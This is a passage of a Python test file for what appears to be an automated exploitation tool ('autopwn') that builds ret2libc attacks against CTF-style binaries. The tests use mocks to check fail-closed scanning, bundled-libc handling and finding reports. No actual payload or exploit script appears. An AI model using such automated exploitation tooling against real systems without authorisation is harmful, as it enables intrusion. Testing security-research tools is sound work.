        def disassemble(self, code, base, **kwargs):
            if base in raise_at:
                raise RuntimeError("undecodable bytes")
            return [{"mnemonic": "call", "op_str": "not_a_hex_address", "address": base + 1, "size": 5}]

    return _Impl()


def test_derive_overflow_function_skips_unreadable_undecodable_and_raising_heuristic(monkeypatch):
    from triage_web.autopwn import strat_ret2libc

    # the re-entry scan's fail-closed branches: a function whose bytes cannot
    # be read (empty code), a function capstone cannot decode, and a call
    # operand that is not a hex address are all skipped - and a raising
    # overflow-sites heuristic degrades to "no site" instead of propagating
    code = {
        0x1000: b"\x55\xe8\x1a\x01\x00\x00\xc3",  # badop_fn: operand is not hex
        0x1200: b"\x55\xe8\x1a\x01\x00\x00\xc3",  # raise_fn: decode raises
        # empty_fn@0x1400 has no readable bytes
    }
    ldr = _FakeLdr(
        [{"name": "read", "address": 0x1120}],
        [("badop_fn", 0x1000), ("raise_fn", 0x1200), ("empty_fn", 0x1400)],
        code,
    )

    def _boom(*a, **k):
        raise RuntimeError("heuristic boom")

    monkeypatch.setattr(strat_ret2libc, "overflow_sites", _boom)
    assert strat_ret2libc._derive_overflow_function(ldr, _PartialDisasm({0x1200}), {"read"}) is None


def test_derive_ret_site_skips_unreadable_and_undecodable_regions():
    from triage_web.autopwn.strat_ret2libc import _derive_ret_site

    # the ret-site scan's fail-closed branches: unreadable bytes are skipped,
    # undecodable bytes are skipped, and a non-hex call operand is skipped -
    # with no viable site left the derivation stays None (fail closed)
    code = {
        0x1000: b"\x55\x5d\xc3",  # game itself (the scan target symbol)
        0x1200: b"\x55\xe8\x1a\x01\x00\x00\xc3",  # badop operand
        0x1400: b"\x55\xe8\xfa\xfd\xff\xff\xc3",  # decode raises here
        # empty_fn@0x1600 has no readable bytes
    }
    ldr = _FakeLdr(
        [],
        [("game", 0x1000), ("badop_fn", 0x1200), ("raise_fn", 0x1400), ("empty_fn", 0x1600)],
        code,
    )
    assert _derive_ret_site(ldr, _PartialDisasm({0x1400}), "game") is None


def test_ret2libc_companions_libdirs_string_and_list_forms_reach_the_script(monkeypatch, autopwn_samples):
    from pathlib import Path

    from triage_web.autopwn import strat_ret2libc

    def run_path(p):
        return str(Path(p).resolve())

    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 40)
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    base = {"libc": "/srv/bundle/libc.so.6", "ld": "/srv/bundle/ld.so"}
    expected = f"BUNDLED_LIBS = '{run_path('/srv/a')}:{run_path('/srv/b')}'"
    # colon-joined string form rides the companions as-is
    r1 = strat_ret2libc.solve_ret2libc(
        str(autopwn_samples["ret2libc"]), companions={**base, "libdirs": "/srv/a:/srv/b"}
    )
    assert r1.bundled_used is True
    assert expected in captured["script"]
    # list/tuple form is str()-ed component-wise into the same joined libdirs
    r2 = strat_ret2libc.solve_ret2libc(
        str(autopwn_samples["ret2libc"]), companions={**base, "libdirs": ["/srv/a", "/srv/b"]}
    )
    assert r2.bundled_used is True
    assert expected in captured["script"]


def test_run_ret2libc_threads_companions_and_extends_the_finding(monkeypatch):
    from triage_web.autopwn import registry
    from triage_web.autopwn.strat_ret2libc import Ret2LibcResult

    captured: dict = {}

    def fake_solve(path, **kwargs):
        captured.update(kwargs)
        r = Ret2LibcResult(False, leak_fn="puts", offset=72, log=["canary leaked: 0x51a3"])
        r.bundled_used = True
        r.bundled_libc = "libc.so.6 (build-id 490fef840324)"
        return r

    monkeypatch.setattr("triage_web.autopwn.strat_ret2libc.solve_ret2libc", fake_solve)
    ctx = registry.RunCtx(
        path="dummy",
        flag_pattern=None,
        remaining=30.0,
        companions={"libc": "/srv/bundle/libc.so.6", "ld": "/srv/bundle/ld.so"},
    )
    att = registry._run_ret2libc(ctx)
    assert captured["companions"] == {"libc": "/srv/bundle/libc.so.6", "ld": "/srv/bundle/ld.so"}
    assert "bundled=libc.so.6 (build-id 490fef840324)" in att.detail
    assert "canary=leaked" in att.detail
    assert "leak=puts" in att.detail and "offset=72" in att.detail

    # without a canary/bundled result the finding keeps its original shape
    captured.clear()
    monkeypatch.setattr(
        "triage_web.autopwn.strat_ret2libc.solve_ret2libc",
        lambda path, **kwargs: Ret2LibcResult(False, leak_fn="puts", offset=40),
    )
    att = registry._run_ret2libc(registry.RunCtx(path="dummy", flag_pattern=None, remaining=30.0))
    assert "canary=leaked" not in att.detail
    assert "bundled=" not in att.detail


def test_ret2libc_csu_fixture_classifies_into_the_plan(autopwn_samples):
    names = [p.name for p in classify(str(autopwn_samples["ret2libc_csu"]))]
    assert "ret2libc" in names
